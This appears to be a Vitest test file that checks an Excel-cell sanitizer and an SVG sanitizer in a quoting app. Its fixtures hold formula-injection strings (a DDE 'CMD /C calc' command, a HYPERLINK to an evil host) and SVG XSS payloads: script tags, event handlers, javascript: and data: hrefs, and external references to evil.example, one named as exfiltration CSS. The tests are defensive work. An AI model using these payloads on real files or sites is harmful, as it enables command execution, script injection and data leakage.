import { describe, expect, it } from 'vitest';
import { buildQuoteDetailWorkbook, sanitizeExcelCell } from '../excelExportService';
import { sanitizeNestingSvg } from '../../lib/svgSanitizer';
import type { DxfFile, QuoteSummary } from '../../types/quote';

describe('Security Hardening — ExcelJS & Formula Injection (H7)', () => {
  it('neutralizes formula-trigger prefixes on string cells while preserving numbers and safe text', () => {
    expect(sanitizeExcelCell("=CMD|' /C calc'!A0")).toBe("'=CMD|' /C calc'!A0");
    expect(sanitizeExcelCell('+1+1')).toBe("'+1+1");
    expect(sanitizeExcelCell('-2+3')).toBe("'-2+3");
    expect(sanitizeExcelCell('@SUM(A1:A5)')).toBe("'@SUM(A1:A5)");
    expect(sanitizeExcelCell('\t=1+1')).toBe("'\t=1+1");
    expect(sanitizeExcelCell('\r=1+1')).toBe("'\r=1+1");
    expect(sanitizeExcelCell('  =HYPERLINK("http://evil")')).toBe('\'  =HYPERLINK("http://evil")');

    // Real numeric values (including negative discounts) remain untouched numbers
    expect(sanitizeExcelCell(-50000)).toBe(-50000);
    expect(sanitizeExcelCell(125000)).toBe(125000);
    expect(sanitizeExcelCell(Number.NaN)).toBe(0);

    // Normal Vietnamese strings remain clean
    expect(sanitizeExcelCell('Mặt bích DN200 PN16')).toBe('Mặt bích DN200 PN16');
    expect(sanitizeExcelCell(null)).toBe('');
  });

  it('builds a valid .xlsx workbook via ExcelJS and neutralizes malicious part/client names', async () => {
    const maliciousFile: DxfFile = {
      id: 'f1',
      name: '=cmd|\' /C calc\'!A0.dxf',
      path: 'C:/parts/part.dxf',
      size: 1024,
      quantity: 2,
      operations: ['Laser'],
      selected: true,
      status: 'ok',
      materialGroup: 'Mild Steel',
      materialGrade: 'SS400',
      materialThickness: 3,
      totalFabricationCost: 50000,
      metadata: {
        cutLength: 1000,
        pierceCount: 4,
        area: 25000,
        dimensions: { width: 200, height: 125 },
      },
    };

    const summary: QuoteSummary = {
      totalFabricationCost: 50000,
      totalMaterialCost: 40000,
      materialCostsByType: [],
      shipping: 0,
      subtotal: 90000,
      tax: 9000,
      total: 99000,
    };

    const wb = buildQuoteDetailWorkbook(
      {
        files: [maliciousFile],
        summary,
        quoteNumber: 'Q-2026-001',
        client: { id: 'c1', name: '+EvilClient', phone: '0909123456' },
        showFabInQuote: false,
        notes: '@SUM(1,2)',
      },
      { company_name: 'Xưởng CNC SmartCut', phone: '0901234567' },
      { default_validity_days: 7, default_tax_rate: 10 },
    );

    const quoteSheet = wb.getWorksheet('Bao gia');
    expect(quoteSheet).toBeDefined();

    // Check neutralized cells directly in worksheet
    const clientCell = quoteSheet!.getRow(6).getCell(2).value;
    expect(clientCell).toBe("'+EvilClient");
    const partCell = quoteSheet!.getRow(10).getCell(2).value;
    expect(partCell).toBe("'=cmd|' /C calc'!A0.dxf");

    // Verify genuine ZIP/XLSX binary signature (PK\x03\x04)
    const buffer = await wb.xlsx.writeBuffer();
    const bytes = new Uint8Array(buffer as ArrayBuffer);
    expect(bytes.length).toBeGreaterThan(1000);
    expect(bytes[0]).toBe(0x50);
    expect(bytes[1]).toBe(0x4b);
    expect(bytes[2]).toBe(0x03);
    expect(bytes[3]).toBe(0x04);
  });
});

describe('Security Hardening — SVG XSS Sanitization & Sparrow <use href="#..."> (C3 + HIGH-01)', () => {
  it('strips script tags, foreignObject, and inline event handlers while keeping polygon geometry', () => {
    const dirtySvg = `
      <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100" onload="alert(1)">
        <script>window.pwned = true;</script>
        <foreignObject width="50" height="50"><body xmlns="http://www.w3.org/1999/xhtml"><img src=x onerror="alert(2)"/></body></foreignObject>
        <g id="parts">
          <polygon points="0,0 50,0 50,50 0,50" fill="gray" onclick="alert(3)" />
        </g>
      </svg>
    `;

    const clean = sanitizeNestingSvg(dirtySvg);

    expect(clean).not.toMatch(/<script/i);
    expect(clean).not.toMatch(/foreignObject/i);
    expect(clean).not.toMatch(/onload/i);
    expect(clean).not.toMatch(/onerror/i);
    expect(clean).not.toMatch(/onclick/i);
    expect(clean).toContain('<polygon');
    expect(clean).toContain('points="0,0 50,0 50,50 0,50"');
  });

  it('preserves single-sheet sparrow/jagua-rs <use href="#item_..."> internal fragment references while stripping external/javascript/data hrefs', () => {
    const sparrowSingleSheetSvg = `
      <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 1500 3000">
        <defs>
          <g id="item_0_flange_dn200">
            <path d="M 0 0 L 200 0 L 200 120 L 0 120 Z" fill="#78909c" stroke="#263238" />
          </g>
          <g id="item_1:bracket.v2">
            <polygon points="0,0 80,0 80,40 0,40" fill="#90a4ae" />
          </g>
        </defs>
        <g id="container_0">
          <use transform="translate(100 150) rotate(90)" href="#item_0_flange_dn200" />
          <use transform="translate(400 250)" xlink:href="#item_1:bracket.v2" />
          <use href="https://evil.example/payload.svg#pwn" />
          <use xlink:href="javascript:alert(1)" />
          <use href="data:image/svg+xml;base64,PHN2Zy9+" />
          <image href="https://evil.example/beacon.png" width="10" height="10" />
          <feImage xlink:href="https://evil.example/filter.png" />
          <linearGradient id="g_ext" href="https://evil.example/grad.svg#g" />
          <style>@import url("https://evil.example/exfil.css");</style>
          <animateTransform attributeName="transform" type="rotate" />
          <rect width="20" height="20" style="fill: url(https://evil.example/css-leak)" />
          <rect id="safe_grad_rect" width="20" height="20" style="fill: url(#item_0_flange_dn200); opacity: 0.9" />
          <a href="https://evil.example"><rect width="10" height="10" /></a>
        </g>
      </svg>
    `;

    const clean = sanitizeNestingSvg(sparrowSingleSheetSvg);

    // Legitimate jagua-rs single-sheet <use> internal references MUST survive intact
    expect(clean).toContain('id="item_0_flange_dn200"');
    expect(clean).toContain('href="#item_0_flange_dn200"');
    expect(clean).toContain('xlink:href="#item_1:bracket.v2"');
    expect(clean).toContain('transform="translate(100 150) rotate(90)"');
    expect(clean).toContain('id="safe_grad_rect"');

    // External, data:, javascript:, <image>, <feImage>, <style>, SMIL, external CSS url(), and <a> vectors MUST be stripped
    expect(clean).not.toContain('evil.example');
    expect(clean).not.toMatch(/javascript:/i);
    expect(clean).not.toMatch(/data:image/i);
    expect(clean).not.toMatch(/<image\b/i);
    expect(clean).not.toMatch(/<feImage\b/i);
    expect(clean).not.toMatch(/<style\b/i);
    expect(clean).not.toMatch(/<animateTransform\b/i);
    expect(clean).not.toMatch(/<a\b/i);
  });
});
